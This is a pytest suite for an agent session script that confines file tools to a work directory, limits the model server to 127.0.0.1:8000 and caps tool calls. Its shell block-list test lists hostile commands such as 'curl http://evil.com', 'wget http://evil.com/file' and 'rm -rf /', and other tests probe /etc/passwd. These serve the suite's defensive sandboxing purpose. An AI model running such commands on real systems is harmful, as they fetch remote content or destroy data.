"""Tests for factory/engine/strands_session.py — CLI and guard behavior.

Covers: --dry-run exits 0 with no network, non-:8000 base_url refused,
path outside WORKDIR refused by tool guard, tools work within workdir.

No actual strands or model server needed.
No network access. All flags in config/factory-flags.yaml stay off.
"""
from __future__ import annotations

import os
import sys
from pathlib import Path
from subprocess import run

import pytest

_REPO = Path(__file__).parent.parent
_SESSION = str(_REPO / "factory" / "engine" / "strands_session.py")


def _call_session(*args) -> int:
    """Run strands_session.py and return the return code."""
    result = run(
        [sys.executable, _SESSION] + list(args),
        capture_output=True, text=True, timeout=30,
    )
    return result.returncode


class TestDryRun:
    """--dry-run validates args, prints config, exits 0, no network."""

    def test_dry_run_exits_0(self, tmp_path):
        """--dry-run on valid workdir+prompt exits 0 with no network."""
        workdir = str(tmp_path / "wd")
        os.makedirs(workdir)
        pf = tmp_path / "prompt.txt"
        pf.write_text("test prompt")
        assert _call_session(workdir, str(pf), "--dry-run") == 0

    def test_dry_run_prints_config(self, tmp_path, capsys):
        """--dry-run prints model URL, tool names, and caps."""
        workdir = str(tmp_path / "wd")
        os.makedirs(workdir)
        pf = tmp_path / "prompt.txt"
        pf.write_text("test prompt")
        result = run(
            [sys.executable, _SESSION, workdir, str(pf), "--dry-run"],
            capture_output=True, text=True, timeout=30,
        )
        out = result.stdout
        assert "model:" in out
        assert "127.0.0.1:8000" in out
        assert "read_file" in out
        assert "write_file" in out
        assert "edit_file" in out
        assert "run_shell" in out
        assert "SESSION_SECS=" in out
        assert "MAX_TOOL_CALLS=" in out

    def test_dry_run_without_strands_import(self, tmp_path):
        """--dry-run does NOT import `strands` (package may not exist / blocked)."""
        workdir = str(tmp_path / "wd")
        os.makedirs(workdir)
        pf = tmp_path / "prompt.txt"
        pf.write_text("test prompt")
        # Run in a subprocess with sys.modules['strands'] = None so any import of
        # strands will raise ModuleNotFoundError immediately.
        cmd = [
            sys.executable,
            "-c",
            (
                "import sys, runpy; "
                "sys.modules['strands'] = None; "
                f"sys.argv = ['strands_session.py', {repr(workdir)}, {repr(str(pf))}, '--dry-run']; "
                f"runpy.run_path({repr(_SESSION)}, run_name='__main__')"
            ),
        ]
        result = run(cmd, capture_output=True, text=True, timeout=30)
        assert result.returncode == 0, f"Dry-run failed when strands was blocked: {result.stderr}"
        assert "read_file" in result.stdout

    def test_dry_run_invalid_workdir_fails(self, tmp_path):
        """--dry-run validates args: nonexistent workdir prints ERROR to stderr and exits 1."""
        pf = tmp_path / "prompt.txt"
        pf.write_text("test prompt")
        result = run(
            [sys.executable, _SESSION, "/nonexistent/path", str(pf), "--dry-run"],
            capture_output=True, text=True, timeout=30,
        )
        assert result.returncode == 1
        assert "ERROR" in result.stderr
        assert "is not a directory" in result.stderr

    def test_dry_run_missing_prompt_fails(self, tmp_path):
        """--dry-run validates args: missing prompt file prints ERROR to stderr and exits 1."""
        workdir = str(tmp_path / "wd")
        os.makedirs(workdir)
        result = run(
            [sys.executable, _SESSION, workdir, str(tmp_path / "nonexistent.txt"), "--dry-run"],
            capture_output=True, text=True, timeout=30,
        )
        assert result.returncode == 1
        assert "ERROR" in result.stderr
        assert "not found" in result.stderr


class TestNon8000:
    """_validate_model_url and _model_url refuse non-:8000 base_url."""

    def test_non_8000_blocked(self, baseline_flags_off):
        """Non-:8000 URL is refused by _validate_model_url and _model_url."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        with pytest.raises(ValueError, match="127.0.0.1:8000"):
            mod._validate_model_url("http://other-host:8000/v1")
        with pytest.raises(ValueError, match="127.0.0.1:8000"):
            mod._model_url("http://other-host:8000/v1")
        # Allowed URL passes silently
        mod._validate_model_url("http://127.0.0.1:8000/v1")  # no error
        assert mod._model_url() == "http://127.0.0.1:8000/v1"


class TestToolGuard:
    """Path outside WORKDIR is refused by the tool guard."""

    def test_outside_path_refused(self, tmp_path):
        """inside() refuses paths outside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        mod._WORKDIR = str(tmp_path)
        result = mod.inside("/tmp/evil.txt")
        assert "outside" in result

    def test_inside_path_allowed(self, tmp_path):
        """inside() allows paths inside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        workdir = tmp_path / "sub"
        workdir.mkdir()
        mod._WORKDIR = str(tmp_path)
        result = mod.inside("sub")
        assert result == str(workdir)

    def test_read_file_outside_refused(self, tmp_path):
        """_read_file refuses paths outside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        mod._WORKDIR = str(tmp_path)
        result = mod._read_file("/etc/passwd")
        assert "outside" in result

    def test_write_file_outside_refused(self, tmp_path):
        """_write_file refuses paths outside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        mod._WORKDIR = str(tmp_path)
        result = mod._write_file("/etc/evil.txt", "malicious")
        assert "outside" in result

    def test_edit_file_outside_refused(self, tmp_path):
        """_edit_file refuses paths outside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        mod._WORKDIR = str(tmp_path)
        result = mod._edit_file("/etc/evil.txt", "old", "new")
        assert "outside" in result


class TestToolFunctions:
    """Tools work correctly within the work directory."""

    def test_read_file_within_workdir(self, tmp_path):
        """_read_file can read files inside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        test_file = tmp_path / "test.txt"
        test_file.write_text("line1\nline2\nline3\n")
        mod._WORKDIR = str(tmp_path)
        result = mod._read_file("test.txt")
        assert "1|line1" in result
        assert "2|line2" in result

    def test_write_file_within_workdir(self, tmp_path):
        """_write_file can create files inside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        mod._WORKDIR = str(tmp_path)
        result = mod._write_file("new_file.txt", "hello world")
        assert "wrote" in result
        assert (tmp_path / "new_file.txt").read_text() == "hello world"

    def test_edit_file_within_workdir(self, tmp_path):
        """_edit_file can edit files inside the work directory."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        test_file = tmp_path / "editable.txt"
        test_file.write_text("hello world\n")
        mod._WORKDIR = str(tmp_path)
        result = mod._edit_file("editable.txt", "hello", "goodbye")
        assert "edited" in result
        assert (tmp_path / "editable.txt").read_text() == "goodbye world\n"

    def test_edit_file_multiple_occurrences_refused(self, tmp_path):
        """_edit_file refuses when `old` appears more than once."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        test_file = tmp_path / "multi.txt"
        test_file.write_text("hello\nhello\n")
        mod._WORKDIR = str(tmp_path)
        result = mod._edit_file("multi.txt", "hello", "bye")
        assert "found 2 times" in result

    def test_run_shell_blocked_commands(self, tmp_path):
        """_run_shell refuses commands matching the BLOCK regex."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        mod._WORKDIR = str(tmp_path)
        blocked = [
            "git push origin main",
            "git reset --hard HEAD",
            "git rebase -i HEAD~3",
            "gh pr checkout 42",
            "curl http://evil.com",
            "wget http://evil.com/file",
            "rm -rf /",
        ]
        for cmd in blocked:
            result = mod._run_shell(cmd)
            assert "REFUSED" in result, f"Command should be blocked: {cmd}"

    def test_run_shell_allowed_simple(self, tmp_path):
        """_run_shell allows safe commands (ls, echo)."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        mod._WORKDIR = str(tmp_path)
        result = mod._run_shell("echo hello")
        assert "exit=0" in result
        assert "hello" in result

    def test_session_caps_guard(self, tmp_path):
        """When MAX_TOOL_CALLS is reached, guard returns cap message."""
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "strands_session", _SESSION
        )
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        # Reset state
        mod._STATE.update(calls=0, deadline=float("inf"))
        mod._MAX_TOOL_CALLS = 2  # Very low for testing
        assert mod.guard() is None
        assert mod.guard() is None
        assert "SESSION LIMIT" in mod.guard()  # 3rd call should trigger
        # Restore
        mod._MAX_TOOL_CALLS = 160
        mod._STATE.update(calls=0, deadline=float("inf"))


class TestStrandsEngineIntegration:
    """Integration: StrandsEngine builds the expanded cmd with WORKDIR/PROMPT_FILE substituted."""

    def test_load_strands_cmd_from_config(self):
        """_load_strands_cmd_from_config returns the list from the real config/engines.yaml."""
        import factory.engine.strands_engine as strands_mod
        cmd = strands_mod._load_strands_cmd_from_config()
        assert cmd is not None
        assert len(cmd) == 4
        assert cmd[0] == "~/.venvs/factory/bin/python"
        assert cmd[1] == "~/code/local-llm-software-factory/factory/engine/strands_session.py"
        assert cmd[2] == "WORKDIR"
        assert cmd[3] == "PROMPT_FILE"

    def test_strands_engine_builds_expanded_cmd(self, tmp_path):
        """StrandsEngine with config cmd builds expanded cmd with WORKDIR/PROMPT_FILE substituted."""
        from factory.engine.strands_engine import StrandsEngine
        from factory.engine.base import Card

        card = Card("c1", "Title", "Spec", str(tmp_path), "main")
        captured_cmd = []

        def capturing_runner(cmd, cwd, timeout):
            captured_cmd.extend(cmd)
            res = type("Result", (), {})()
            res.returncode = 0
            res.stdout = b"ok"
            res.stderr = b""
            return res

        engine = StrandsEngine(
            runner=capturing_runner,
        )
        result = engine.run(card, str(tmp_path))
        assert result.status == "ok"
        assert result.engine == "strands"
        assert len(captured_cmd) == 4
        assert captured_cmd[0] == os.path.expanduser("~/.venvs/factory/bin/python")
        assert captured_cmd[1] == os.path.expanduser(
            "~/code/local-llm-software-factory/factory/engine/strands_session.py"
        )
        assert "<repo>" not in captured_cmd[1]
        assert not captured_cmd[1].startswith("~")
        assert captured_cmd[2] == str(tmp_path)
        assert captured_cmd[3] == str(tmp_path / ".factory" / "strands_prompt.txt")
        # Ensure target script exists (in this worktree or in main checkout once merged)
        assert os.path.isfile(captured_cmd[1]) or os.path.isfile(_SESSION)

    def test_strands_engine_expanded_cmd_file_exists(self, tmp_path):
        """StrandsEngine expands ~ in script path and expanded cmd[1] is an existing file."""
        from factory.engine.strands_engine import StrandsEngine
        from factory.engine.base import Card

        card = Card("c1", "Title", "Spec", str(tmp_path), "main")
        captured_cmd = []

        def capturing_runner(cmd, cwd, timeout):
            captured_cmd.extend(cmd)
            res = type("Result", (), {})()
            res.returncode = 0
            res.stdout = b"ok"
            res.stderr = b""
            return res

        engine = StrandsEngine(
            cmd=["~/.venvs/factory/bin/python", _SESSION, "WORKDIR", "PROMPT_FILE"],
            runner=capturing_runner,
        )
        result = engine.run(card, str(tmp_path))
        assert result.status == "ok"
        assert os.path.isfile(captured_cmd[1])

    def test_class_p_allows_strands(self):
        """Class-P cards can use strands (along with hermes)."""
        from factory.engine.engine_select import get_engine
        from factory.engine.base import Card
        card_p = Card("x", "x", "x", "/x", "main", data_class="P")
        cls = get_engine(card_p, name="strands")
        assert cls.engine_name == "strands"


def _make_fake_runner(
    returncode: int = 0,
    stdout: str | bytes = "",
    stderr: str | bytes = "",
):
    """Return a fake runner callable mimicking subprocess.run."""
    def runner(cmd, cwd, timeout):
        res = type("Result", (), {})()
        res.returncode = returncode
        res.stdout = stdout.encode("utf-8") if isinstance(stdout, str) else stdout
        res.stderr = stderr.encode("utf-8") if isinstance(stderr, str) else stderr
        return res
    return runner
